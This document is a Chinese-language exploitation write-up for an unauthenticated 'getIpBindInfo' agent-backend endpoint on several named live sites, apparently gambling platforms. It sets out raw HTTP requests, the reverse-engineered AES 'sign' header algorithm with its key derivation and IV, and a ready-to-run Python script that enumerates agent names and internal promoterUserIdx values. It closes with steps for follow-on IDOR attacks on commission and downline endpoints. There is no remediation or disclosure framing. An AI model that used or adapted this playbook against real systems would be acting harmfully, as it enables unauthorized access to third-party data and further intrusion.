# 代理后台 getIpBindInfo 未鉴权 → 代理名 / promoterUserIdx 枚举

## 0. 同一条路由的租户矩阵（确认是堆栈级问题，不是单站配置失误）
| 租户 siteCode | API 域名 | 命中 | 备注 |
|---|---|---|---|
| 1366 | www.jxgj.one（前端 jxyl2.vip） | promoterUserIdx 556249707 等 | 需 sign 头（前端算法见下） |
| 2288 | 8cc003.com | 88888→502106779、123456→702229031 | **不带 sign / 不带 x-custom-referer 也通**，只带 x-version + x-request-id 即可 |
| 2327 | be92be3.g-t7owmqpqmu.com 等镜像域 | 命中 | 同栈运营方网关 |
新目标先确定 siteCode 与可用币种，再照抄第 2 步报文。

## 1. 前置条件
- 能访问大厅 API 域名（代理后台前端在 `https://<lobby-host>/agent/#/login`）。
- 无需任何账号、Cookie、Token（**token 头留空即可**，这是漏洞本体）。
- 前端公共头：`siteCode` / `x-version` / `x-request-id` / `device` / `x-data-mode: json_cipher`，
  可选 `sign` / `x-custom-referer`（siteCode=2288 实测可省；siteCode=1366 需带）。
  - `sign` 前端算法：明文 = `serverTime + x-request-id`，key = `md5(T + md5(T))[2:18]`（T=前端 staticToken），
    IV = `5421698523412578`，AES-128-CBC → base64。
  - 拿不到算法时，直接抓一份浏览器同源请求的头复用（sign 只绑 serverTime + x-request-id）。
- 本接口用**明文 JSON body**，不需要 `json_cipher` 信封（`x-data-mode: json_cipher` 头照带即可）。
- 币种必须是该租户 enabled 的（2288=USDT；2327=CNY），否则业务码 41000「币种已关闭」。

## 2. 主判据请求（siteCode=2288 实测原始报文）
```http
POST /hall/api/agent/promote/getIpBindInfo?currency=USDT&language=zh&platformType=5&osType=0 HTTP/1.1
Host: 8cc003.com
token: 
siteCode: 2288
x-data-mode: json_cipher
x-version: 8.1.0
x-request-id: <随机UUID>
device: <随机UUID>
Content-Type: application/json

{"agentName":"88888","channelId":0,"currency":"USDT"}
```
命中回显：
```json
HTTP/1.1 200
{"code":1,"msg":"返回成功","time":1794431066,
 "data":{"promoterUserIdx":502106779,"currency":"USDT"}}
```
siteCode=1366 版本（带 siteCode 放在 query 里、带 sign）：
```http
POST /hall/api/agent/promote/getIpBindInfo?siteCode=1366&currency=USDT&language=zh&platformType=5 HTTP/1.1
Host: www.<api-host>
content-type: application/json
token:
x-data-mode: json_cipher
sitecode: 1366
x-custom-referer: https://<lobby-host>/agent/#/login

{"agentName":"88888","channelId":0,"currency":"USDT"}
```

## 3. 两态 oracle（必做，排除固定回显）
同一请求只换 `agentName`（每次换新的 x-request-id）：
- 存在的代理 → `data.promoterUserIdx` 为非 0 整数
  - siteCode=2288：88888→502106779、123456→702229031
  - siteCode=1366：123456→115732056、88888→556249707、55555→218407145
- 不存在的名字 → `{"code":1,"msg":"返回成功","data":{}}`（空对象）
  - 实测 55555 / 100001 / zz-nonexist-4656 / zzz-i4158-nonexist / API000
- 补充验证：`channelId` 0..6 扫描时，0 返回 promoterUserIdx，1..6 恒返回 `regPkgId=888`，
  说明 data 由服务端按 branch 填充，不是回显。

## 4. token 无关性三变体（证明不是「会话内自读」）
同一 body，只改 `token` 头：
| token 头 | 结果 |
|---|---|
| 留空 | 200，promoterUserIdx 正常返回 |
| 前端公开静态游客 token | 200，同上（两租户均一致） |
| 随机伪造 `zzzz-badtoken` | 200，同上 |
三者一致 ⇒ 该路由完全没有 token 门禁。

## 5. 同命名空间兄弟接口（对照，用来证明「只有这条漏挂鉴权」）
```http
GET /hall/api/agent/promote/config/sensitiveData?siteCode=<SITE>&currency=USDT&language=zh&platformType=5
Host: <api-host>
token:
x-data-mode: json_cipher
```
- 随机 token → `{"err_code":410099,"code":-1,"msg":"当前设备已被登出"}`（siteCode=2288 上
  `getCreateAccountConfig` 同样 410099）。
- 注意：siteCode=1366 上 `config/sensitiveData` 用空 token / 游客 token 能拿 200 + `encryptString`
  （AES 解密后约 11777B，`data.dataList` 为报表字段「脱敏 / 可见性」开关），只有随机 token 被拒。
  ⇒ 该接口在 1366 上是「token 有校验但游客 token 有效」，在 2288 上是「空 token 也拒」，
    而 `getIpBindInfo` 两租户都零校验 —— 差异成立。

## 6. 阴性对照（排除「路由不存在碰巧成功」）
`GET /hall/api/agent/promote/apiManage`、`/apiKey`、`/whiteIpList` 等 100+ 路由 →
`404` + 9 字节纯文本 `Not Found`。说明该命名空间确实没有 API 管理功能面，
确证的泄露来自 `getIpBindInfo` 这条真实路由。

## 7. 复现脚本
```python
#!/usr/bin/env python3
# pip install requests
import sys, uuid
import requests

BASE     = "https://8cc003.com"   # 大厅 API 域名
SITE     = "2288"                 # 目标租户 siteCode
TOKEN    = ""                     # 留空即可，本接口不校验
CURRENCY = "USDT"                 # 必须是该租户 enabled 币种
VERSION  = "8.1.0"                # 从该站前端静态资源里抄

def headers(rid):
    return {
        "Content-Type": "application/json",
        "token": TOKEN,
        "siteCode": SITE,
        "x-data-mode": "json_cipher",
        "x-version": VERSION,
        "x-request-id": rid,
        "device": str(uuid.uuid4()),
        # 部分租户（1366）需要下面两个头，能带就带
        # "x-custom-referer": "https://<lobby-host>/agent/#/login",
        # "sign": make_sign(str(int(time.time())), rid, STATIC_TOKEN),
    }

def probe(name):
    rid = str(uuid.uuid4())
    url = f"{BASE}/hall/api/agent/promote/getIpBindInfo"
    params = {"currency": CURRENCY, "language": "zh", "platformType": 5, "osType": 0}
    body = {"agentName": name, "channelId": 0, "currency": CURRENCY}
    r = requests.post(url, params=params, headers=headers(rid), json=body, timeout=15)
    return r.status_code, r.text

if __name__ == "__main__":
    for n in (sys.argv[1:] or ["88888", "123456", "zz-nonexist-4656"]):
        code, text = probe(n)
        hit = '"promoterUserIdx"' in text
        print(f"[{'HIT ' if hit else 'MISS'}] {n} -> {code} {text[:200]}")
```
sign 生成（仅 siteCode=1366 这类需要 sign 的租户）：
```python
import base64, hashlib
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
IV = b"5421698523412578"
def make_sign(server_time, req_id, T):
    k = hashlib.md5((T + hashlib.md5(T.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()
    return base64.b64encode(AES.new(k, AES.MODE_CBC, IV).encrypt(pad((server_time + req_id).encode(), 16))).decode()
```

## 8. 常见失败原因
- **缺 x-version + x-request-id**：落到头级规则，回 13 字节 403（不是业务报错，看响应体长度就能识别）。
- **只改 body 不换 x-request-id**：部分网关按 request-id 去重/缓存，会回上一次结果，误判「所有名字都命中」。
- **签名过期**：`sign` 绑 serverTime，服务端有时钟窗口；本机时间偏差大会被业务码拒（不是 401，注意看 code/msg）。
- **走系统代理落到不同边缘/不同租户**：加 `--noproxy '*'` 或固定出口；`siteCode` 与 Host 必须匹配同一租户。
- **币种不是该租户 enabled 的**：41000「币种已关闭」，换 CNY/USDT 逐个试（不同租户开关不同）。
- **把 `data:{}` 当失败**：空对象是「代理名不存在」的**正常负态**，不是接口不可用。
- **拿 404「Not Found」当接口没了**：该命名空间只有少量路由存在，先确认路径拼写（`agent/promote/getIpBindInfo`）。

## 9. 后续利用方向
拿到 `promoterUserIdx` 后，用它作为对象标识去打代理报表 / 佣金 / 下线列表一类接口，
做对象级访问控制（IDOR / 访问控制验证读）测试；代理名本身可从推广链接、邀请码、客服对话里批量提取。